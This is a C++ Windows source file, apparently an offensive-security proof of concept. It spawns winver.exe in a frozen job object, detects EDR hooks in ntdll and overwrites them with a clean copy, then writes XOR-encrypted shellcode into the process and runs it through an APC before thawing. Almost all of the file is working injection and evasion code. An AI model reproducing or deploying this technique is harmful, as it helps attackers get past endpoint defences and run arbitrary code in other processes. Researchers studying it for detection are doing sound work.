#include <Windows.h>
#include <psapi.h>
#include <iostream>
#include <vector>
#include "Imports.h"
#include "HelperFunctions.h"


typedef NTSTATUS(NTAPI* pNtSetInformationJobObject)(HANDLE, JOBOBJECTINFOCLASS, PVOID, ULONG);
typedef NTSTATUS(NTAPI* pNtAssignProcessToJobObject)(HANDLE, HANDLE);
typedef NTSTATUS(NTAPI* pNtCreateJobObject)(PHANDLE, ACCESS_MASK, PCOBJECT_ATTRIBUTES);
typedef NTSTATUS(NTAPI* pNtQueueApcThread)(HANDLE, PVOID, PVOID, PVOID, PVOID);
typedef NTSTATUS(NTAPI* pNtWriteVirtualMemory)(HANDLE, PVOID, PVOID, ULONG, PULONG);
typedef NTSTATUS(NTAPI* pNtAllocateVirtualMemoryEx)(HANDLE, PVOID*, PSIZE_T, ULONG, ULONG, PVOID, ULONG);


BOOL CheckForHooks(LPVOID addr) {

	BYTE prologue[] = { 0x4C, 0x8B, 0xD1, 0xB8 };
	if (memcmp(addr, prologue, sizeof(prologue)) != 0)
		return TRUE;

	BYTE epilogue[] = { 0x0F, 0x05, 0xC3 };
	BOOL found = FALSE;
	for (int i = 8; i < 32; i++) {
		if (memcmp((BYTE*)addr + i, epilogue, sizeof(epilogue)) == 0) {
			found = TRUE;
			break;
		}
	}

	return !found;
}

int main()
{
	PIMAGE_DOS_HEADER DosHeader = NULL;
	PIMAGE_NT_HEADERS NtHeader = NULL;

    HANDLE hJob = NULL;

	JOBOBJECT_FREEZE_INFORMATION freezeInfo = { 0 };
	freezeInfo.FreezeOperation = 1; // Initiate freeze
	freezeInfo.Freeze = TRUE;

	NTSTATUS status;
	SIZE_T dwRead = 0;
	SIZE_T attrListSize = 0;
	DWORD oldProtect = 0;
	BOOL bSuccess = FALSE;

	HMODULE hNtDll = FindModuleBase(L"ntdll.dll");
	MODULEINFO mi;
	
	LPVOID pNtdll = NULL;
	std::vector<PVOID> hookedFunctions;

	STARTUPINFOEXW siEx = { 0 };
	ZeroMemory(&siEx, sizeof(siEx));
	siEx.StartupInfo.cb = sizeof(siEx);

	PROCESS_INFORMATION pi;

	
	pNtQueueApcThread NtQueueApcThread = (pNtQueueApcThread)MyGetProcAddress(hNtDll, (char*)"NtQueueApcThread");
	pNtWriteVirtualMemory NtWriteVirtualMemory = (pNtWriteVirtualMemory)MyGetProcAddress(hNtDll, (char*)"NtWriteVirtualMemory");
	pNtAllocateVirtualMemoryEx NtAllocateVirtualMemoryEx = (pNtAllocateVirtualMemoryEx)MyGetProcAddress(hNtDll, (char*)"NtAllocateVirtualMemoryEx");
    pNtSetInformationJobObject NtSetInformationJobObject = (pNtSetInformationJobObject)MyGetProcAddress(hNtDll, (char*)"NtSetInformationJobObject");
    pNtAssignProcessToJobObject NtAssignProcessToJobObject = (pNtAssignProcessToJobObject)MyGetProcAddress(hNtDll, (char*)"NtAssignProcessToJobObject");
    pNtCreateJobObject NtCreateJobObject = (pNtCreateJobObject)MyGetProcAddress(hNtDll, (char*)"NtCreateJobObject");

	if (NtSetInformationJobObject == NULL || NtAssignProcessToJobObject == NULL || NtCreateJobObject == NULL) {
		SetColor(BRIGHT_RED);
		std::cerr << "[-] Could not resolve functions " << std::endl;
		exit(1);
	}

	hookedFunctions.push_back(NtQueueApcThread);
	hookedFunctions.push_back(NtWriteVirtualMemory);
	hookedFunctions.push_back(NtAllocateVirtualMemoryEx);

	status = NtCreateJobObject(&hJob, STANDARD_RIGHTS_ALL | 63, NULL);
	if (!NT_SUCCESS(status)) {
		SetColor(BRIGHT_RED);
		wprintf_s(L"[-] Error: 0x%X\n", status);
		CloseHandle(hJob);
		exit(1);
	}

	status = NtSetInformationJobObject(hJob, (JOBOBJECTINFOCLASS)JobObjectFreezeInformation, &freezeInfo, sizeof(freezeInfo));
	if (!NT_SUCCESS(status)) {
		SetColor(BRIGHT_RED);
		wprintf_s(L"[-] Error: 0x%X\n", status);
		CloseHandle(hJob);
		exit(1);
	}


	InitializeProcThreadAttributeList(NULL, 1, 0, &attrListSize);
	siEx.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrListSize);
	if (!siEx.lpAttributeList) {
		SetColor(BRIGHT_RED);
		wprintf_s(L"[-] Error in the attribute list allocation.\n");
		CloseHandle(hJob);
		exit(1);
	}
	if (!InitializeProcThreadAttributeList(siEx.lpAttributeList, 1, 0, &attrListSize)) {
		SetColor(BRIGHT_RED);
		std::cerr << "[-] Error initialising the attribute list. Error: " << GetLastError() << std::endl;
		HeapFree(GetProcessHeap(), 0, siEx.lpAttributeList);
		CloseHandle(hJob);
		exit(1);
	}

	if (!UpdateProcThreadAttribute(
		siEx.lpAttributeList,
		0,
		PROC_THREAD_ATTRIBUTE_JOB_LIST,
		&hJob,
		sizeof(HANDLE),
		NULL,
		NULL))
	{
		SetColor(BRIGHT_RED);
		std::cerr << "[-] Error updating the attribute list. Error: " << GetLastError() << std::endl;
		DeleteProcThreadAttributeList(siEx.lpAttributeList);
		HeapFree(GetProcessHeap(), 0, siEx.lpAttributeList);
		CloseHandle(hJob);
		exit(1);
	}


	if (!CreateProcessW(
		L"C:\\Windows\\System32\\winver.exe",
		NULL,
		NULL,
		NULL,
		FALSE,
		EXTENDED_STARTUPINFO_PRESENT,
		NULL,
		NULL,
		&siEx.StartupInfo,
		&pi))
	{
		SetColor(BRIGHT_RED);
		std::cerr << "[-] CreateProcessW failed: " << GetLastError() << std::endl;
		DeleteProcThreadAttributeList(siEx.lpAttributeList);
		HeapFree(GetProcessHeap(), 0, siEx.lpAttributeList);
		CloseHandle(hJob);
		exit(1);
	}
	SetColor(BRIGHT_CYAN);
	std::cout << "[*] Process started in Pre-Frozen Job! PID: " << pi.dwProcessId << std::endl;


	DeleteProcThreadAttributeList(siEx.lpAttributeList);
	HeapFree(GetProcessHeap(), 0, siEx.lpAttributeList);


	for (PVOID hookedFunction : hookedFunctions) {
		if (CheckForHooks(hookedFunction)) {
			SetColor(BRIGHT_RED);
			std::cerr << "\t[!] Hook detected!" << std::endl;
			std::cerr << "\t[#] Press enter for unhooking" << std::endl; // was addded just for showing in WinDbg
			getchar();
			goto UNHOOK;
		}
	}

	SetColor(BRIGHT_GREEN);
	std::cerr << "\t[*] No hooks detected" << std::endl;
	goto INJECTION;


UNHOOK:
	GetModuleInformation((HANDLE)-1, hNtDll, &mi, sizeof(mi));

	pNtdll = HeapAlloc(GetProcessHeap(), 0, mi.SizeOfImage);
	
	bSuccess = ReadProcessMemory(pi.hProcess, (LPCVOID)mi.lpBaseOfDll, pNtdll, mi.SizeOfImage, &dwRead);
	if (!bSuccess) {
		SetColor(BRIGHT_RED);
		std::cerr << "[-] Failed in reading ntdll: " << GetLastError() << std::endl;
		exit(1);
	}

	DosHeader = (PIMAGE_DOS_HEADER)pNtdll;
	NtHeader = (PIMAGE_NT_HEADERS)((DWORD64)pNtdll + DosHeader->e_lfanew);


	for (int i = 0; i < NtHeader->FileHeader.NumberOfSections; i++) {
		PIMAGE_SECTION_HEADER sectionHdr = (PIMAGE_SECTION_HEADER)((DWORD64)IMAGE_FIRST_SECTION(NtHeader) + ((DWORD64)IMAGE_SIZEOF_SECTION_HEADER * i));

		char txt[] = ".text\0";

		if (!_stricmp((char*)sectionHdr->Name, txt)) {

			BOOL result = VirtualProtect((LPVOID)((DWORD64)hNtDll + sectionHdr->VirtualAddress),
				sectionHdr->Misc.VirtualSize, PAGE_EXECUTE_READWRITE, &oldProtect);
			if (!result) {
				SetColor(BRIGHT_RED);
				std::cerr << "[-] Failed to change the protection: " << GetLastError() << std::endl;
				return FALSE;
			}

			memcpy((LPVOID)((DWORD64)hNtDll + sectionHdr->VirtualAddress), (LPVOID)((DWORD64)pNtdll + sectionHdr->VirtualAddress), sectionHdr->Misc.VirtualSize);

			result = VirtualProtect((LPVOID)((DWORD64)hNtDll + sectionHdr->VirtualAddress),
				sectionHdr->Misc.VirtualSize, oldProtect, &oldProtect);
			if (!result) {
				SetColor(BRIGHT_RED);
				std::cerr << "[-] Failed to change the protection: " << GetLastError() << std::endl;
				return FALSE;
			}

		}
	}

INJECTION:
	SetColor(BRIGHT_CYAN);
	std::cout << "[*] Ntdll was cleaned" << std::endl;
	std::cout << "[*] Proceeding with injection..." << std::endl;

	unsigned char myCode[] = { 0x3a, 0x3a, 0x3a, 0x56, 0xe2, 0x2b, 0x4e, 0x5a, 0x55, 0x55, 0x55, 0x42, 0x7a, 0xaa, 0xaa, 0xaa, 0xeb, 0xfb, 0xeb, 0xfa, 0xf8, 0xfb, 0xfc, 0xe2, 0x9b, 0x78, 0xcf, 0xe2, 0x21, 0xf8, 0xca, 0x94, 0xe2, 0x21, 0xf8, 0xb2, 0x94, 0xe2, 0x21, 0xf8, 0x8a, 0x94, 0xe2, 0x21, 0xd8, 0xfa, 0x94, 0xe2, 0xa5, 0x1d, 0xe0, 0xe0, 0xe7, 0x9b, 0x63, 0xe2, 0x9b, 0x6a, 0x06, 0x96, 0xcb, 0xd6, 0xa8, 0x86, 0x8a, 0xeb, 0x6b, 0x63, 0xa7, 0xeb, 0xab, 0x6b, 0x48, 0x47, 0xf8, 0xeb, 0xfb, 0x94, 0xe2, 0x21, 0xf8, 0x8a, 0x94, 0x21, 0xe8, 0x96, 0xe2, 0xab, 0x7a, 0x94, 0x21, 0x2a, 0x22, 0xaa, 0xaa, 0xaa, 0xe2, 0x2f, 0x6a, 0xde, 0xc5, 0xe2, 0xab, 0x7a, 0xfa, 0x94, 0x21, 0xe2, 0xb2, 0x94, 0xee, 0x21, 0xea, 0x8a, 0xe3, 0xab, 0x7a, 0x49, 0xf6, 0xe2, 0x55, 0x63, 0x94, 0xeb, 0x21, 0x9e, 0x22, 0xe2, 0xab, 0x7c, 0xe7, 0x9b, 0x63, 0xe2, 0x9b, 0x6a, 0x06, 0xeb, 0x6b, 0x63, 0xa7, 0xeb, 0xab, 0x6b, 0x92, 0x4a, 0xdf, 0x5b, 0x94, 0xe6, 0xa9, 0xe6, 0x8e, 0xa2, 0xef, 0x93, 0x7b, 0xdf, 0x7c, 0xf2, 0x94, 0xee, 0x21, 0xea, 0x8e, 0xe3, 0xab, 0x7a, 0xcc, 0x94, 0xeb, 0x21, 0xa6, 0xe2, 0x94, 0xee, 0x21, 0xea, 0xb6, 0xe3, 0xab, 0x7a, 0x94, 0xeb, 0x21, 0xae, 0x22, 0xe2, 0xab, 0x7a, 0xeb, 0xf2, 0xeb, 0xf2, 0xf4, 0xf3, 0xf0, 0xeb, 0xf2, 0xeb, 0xf3, 0xeb, 0xf0, 0xe2, 0x29, 0x46, 0x8a, 0xeb, 0xf8, 0x55, 0x4a, 0xf2, 0xeb, 0xf3, 0xf0, 0x94, 0xe2, 0x21, 0xb8, 0x43, 0xe3, 0x55, 0x55, 0x55, 0xf7, 0x94, 0xe2, 0x27, 0x27, 0xb0, 0xab, 0xaa, 0xaa, 0xeb, 0x10, 0xe6, 0xdd, 0x8c, 0xad, 0x55, 0x7f, 0xe3, 0x6d, 0x6b, 0xaa, 0xaa, 0xaa, 0xaa, 0x94, 0xe2, 0x27, 0x3f, 0xa4, 0xab, 0xaa, 0xaa, 0x94, 0xe6, 0x27, 0x2f, 0xbe, 0xab, 0xaa, 0xaa, 0xe2, 0x9b, 0x63, 0xeb, 0x10, 0xef, 0x29, 0xfc, 0xad, 0x55, 0x7f, 0xe2, 0x9b, 0x63, 0xeb, 0x10, 0x5a, 0x1f, 0x08, 0xfc, 0x55, 0x7f, 0xc2, 0xcf, 0xc6, 0xc6, 0xc5, 0xaa, 0xc2, 0xcf, 0xc6, 0xc6, 0xc5, 0xaa, 0xdf, 0xd9, 0xcf, 0xd8, 0x99, 0x98, 0x84, 0xce, 0xc6, 0xc6, 0xaa };

	SIZE_T sizeOfCode = sizeof(myCode);
	SIZE_T regionSize = sizeOfCode;

	PVOID remoteMemory = NULL;


	NTSTATUS allocStatus = NtAllocateVirtualMemoryEx(pi.hProcess, &remoteMemory, &regionSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE, NULL, 0);
	if (NT_SUCCESS(allocStatus)) {
		SetColor(BRIGHT_GREEN);
		printf("\t[*] NtAllocateVirtualMemoryEx allocated memory at 0x%p\n", remoteMemory);
	}
	else {

		printf("Error: 0x%X\n", allocStatus);
		CloseHandle(hJob);
		CloseHandle(pi.hThread);
		CloseHandle(pi.hProcess);
		return -1;
	}

	decrypt(myCode, sizeOfCode);

	NTSTATUS writeStatus = NtWriteVirtualMemory(pi.hProcess, remoteMemory, myCode, sizeOfCode, NULL);
	if (NT_SUCCESS(writeStatus)) {
		printf("\t[*] Shellcode was written to 0x%p\n", remoteMemory);
	}
	else {
		printf("[-] Error: 0x%X\n", writeStatus);
		CloseHandle(hJob);
		CloseHandle(pi.hThread);
		CloseHandle(pi.hProcess);
		return 1;
	}

	PTHREAD_START_ROUTINE apcRoutine = (PTHREAD_START_ROUTINE)remoteMemory;
	NTSTATUS statusAPC = NtQueueApcThread(pi.hThread, (PVOID)apcRoutine, NULL, NULL, NULL);

	Sleep(5000000);

	if (!NT_SUCCESS(statusAPC)) {
		SetColor(BRIGHT_RED);
		printf("\t[!] NtQueueApcThread Failed With Error : 0x%X \n", statusAPC);
		return FALSE;
	}
	else {
		SetColor(BRIGHT_GREEN);
		printf("\t[*] NtQueueApcThread successfully queued APC\n");
	}

	SetColor(BRIGHT_CYAN);
	printf("[i] Press Enter for thawing....\n");
	getchar();

	freezeInfo.FreezeOperation = 1; // Unfreeze operation
	freezeInfo.Freeze = FALSE;


	NTSTATUS unfreezeStatus = NtSetInformationJobObject(hJob, (JOBOBJECTINFOCLASS)JobObjectFreezeInformation, &freezeInfo, sizeof(freezeInfo));
	if (!NT_SUCCESS(unfreezeStatus)) {
		SetColor(BRIGHT_RED);
		printf("[-] Error: 0x%X\n", unfreezeStatus);
		CloseHandle(hJob);
		return -1;
	}

	SetColor(BRIGHT_CYAN);
	printf("\t[*] Process thawed successfully!\n");

	WaitForSingleObject(pi.hProcess, 0xFFFFFFFF);

	CloseHandle(hJob);
	CloseHandle(pi.hThread);
	CloseHandle(pi.hProcess);

	return 0;
}

